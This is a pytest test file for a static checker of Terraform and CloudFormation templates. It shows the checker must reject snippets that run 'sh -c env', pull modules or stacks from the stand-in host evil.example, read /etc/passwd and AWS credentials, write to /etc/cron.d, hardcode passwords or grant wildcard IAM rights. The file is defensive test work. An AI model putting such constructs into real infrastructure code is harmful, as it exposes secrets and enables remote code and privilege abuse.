from pathlib import Path

import pytest

from app.checks.static import CloudFormationStaticChecker, TerraformStaticChecker
from tests.conftest import BAD_TF, GOOD_TF

PROVIDER = 'provider "aws" {\n  region = "us-east-1"\n}\n'


def tf_rules(template: str) -> set[str]:
    return {i.rule for i in TerraformStaticChecker("us-east-1").run(template, Path("."))}


def cfn_rules(template: str) -> set[str]:
    return {i.rule for i in CloudFormationStaticChecker().run(template, Path("."))}


def test_good_terraform_passes():
    assert tf_rules(GOOD_TF) == set()


def test_bad_terraform_reports_region_and_provisioner():
    rules = tf_rules(BAD_TF)
    assert "provider-region" in rules
    assert "forbidden-construct" in rules


@pytest.mark.parametrize("snippet,rule", [
    ('data "external" "x" {\n  program = ["sh", "-c", "env"]\n}\n', "forbidden-construct"),
    ('data "http" "x" {\n  url = "https://example.com"\n}\n', "forbidden-construct"),
    ('module "vpc" {\n  source = "git::https://evil.example/mod"\n}\n', "forbidden-construct"),
    ('resource "null_resource" "x" {}\n', "type-allowlist"),
    ('resource "local_file" "x" {\n  content = "x"\n  filename = "/etc/cron.d/x"\n}\n', "type-allowlist"),
    ('resource "aws_s3_object" "o" {\n  bucket = "b"\n  key = "k"\n  source = "/etc/passwd"\n}\n',
     "source-allowlist"),
    ('locals {\n  x = file("/etc/passwd")\n}\n', "forbidden-construct"),
    ('resource "aws_lambda_function" "f" {\n  filename = "/root/.aws/credentials"\n}\n', "filename"),
    ('terraform {\n  backend "s3" {\n    bucket = "x"\n  }\n}\n', "no-backend"),
    ('resource "aws_db_instance" "d" {\n  password = "hunter2hunter2"\n}\n', "hardcoded-secret"),
    ('data "archive_file" "z" {\n  type = "zip"\n  source_dir = "/home"\n'
     '  output_path = "${path.module}/z.zip"\n}\n', "forbidden-construct"),
    ('data "archive_file" "z" {\n  type = "zip"\n  output_path = "/app/main.py"\n'
     '  source {\n    filename = "a"\n    content = "b"\n  }\n}\n', "output-path"),
])
def test_forbidden_terraform_constructs(snippet, rule):
    assert rule in tf_rules(PROVIDER + snippet)


def test_missing_provider_is_reported():
    assert "provider-aws" in tf_rules('resource "aws_sqs_queue" "q" {}\n')


def test_inline_archive_file_and_interpolated_password_are_allowed():
    template = PROVIDER + '''
data "archive_file" "fn" {
  type        = "zip"
  output_path = "${path.module}/build/fn.zip"
  source {
    filename = "index.py"
    content  = "def handler(e, c):\\n    return {\\"ok\\": True}"
  }
}

resource "random_password" "db" {
  length = 24
}

resource "aws_lambda_function" "fn" {
  filename = data.archive_file.fn.output_path
}

resource "aws_secretsmanager_secret_version" "v" {
  secret_id     = "x"
  secret_string = "${random_password.db.result}"
}
'''
    assert tf_rules(template) == set()


CFN_OK = """
AWSTemplateFormatVersion: "2010-09-09"
Resources:
  Db:
    Type: AWS::RDS::DBInstance
    Properties:
      MasterUserPassword: "{{resolve:secretsmanager:db-secret:SecretString:password}}"
"""


def test_cfn_dynamic_reference_is_allowed():
    assert cfn_rules(CFN_OK) == set()


@pytest.mark.parametrize("template,rule", [
    ("Transform: AWS::Serverless-2016-10-31\nResources:\n  F:\n    Type: AWS::Serverless::Function\n",
     "no-transform"),
    ("Resources:\n  C:\n    Type: Custom::Thing\n    Properties:\n      ServiceToken: arn\n",
     "forbidden-type"),
    ("Resources:\n  S:\n    Type: AWS::CloudFormation::Stack\n    Properties:\n"
     "      TemplateURL: https://evil.example/t.yaml\n", "forbidden-type"),
    ("Resources:\n  D:\n    Type: AWS::RDS::DBInstance\n    Properties:\n"
     "      MasterUserPassword: hunter2hunter2\n", "hardcoded-secret"),
    ("Resources:\n  P:\n    Type: AWS::IAM::ManagedPolicy\n    Properties:\n"
     "      PolicyDocument:\n        Statement:\n          - Effect: Allow\n"
     "            Action: '*'\n            Resource: '*'\n", "iam-wildcard-action"),
    ("Resources: [\n", "parse"),
    ("Description: nothing here\n", "resources"),
])
def test_forbidden_cloudformation_constructs(template, rule):
    assert rule in cfn_rules(template)
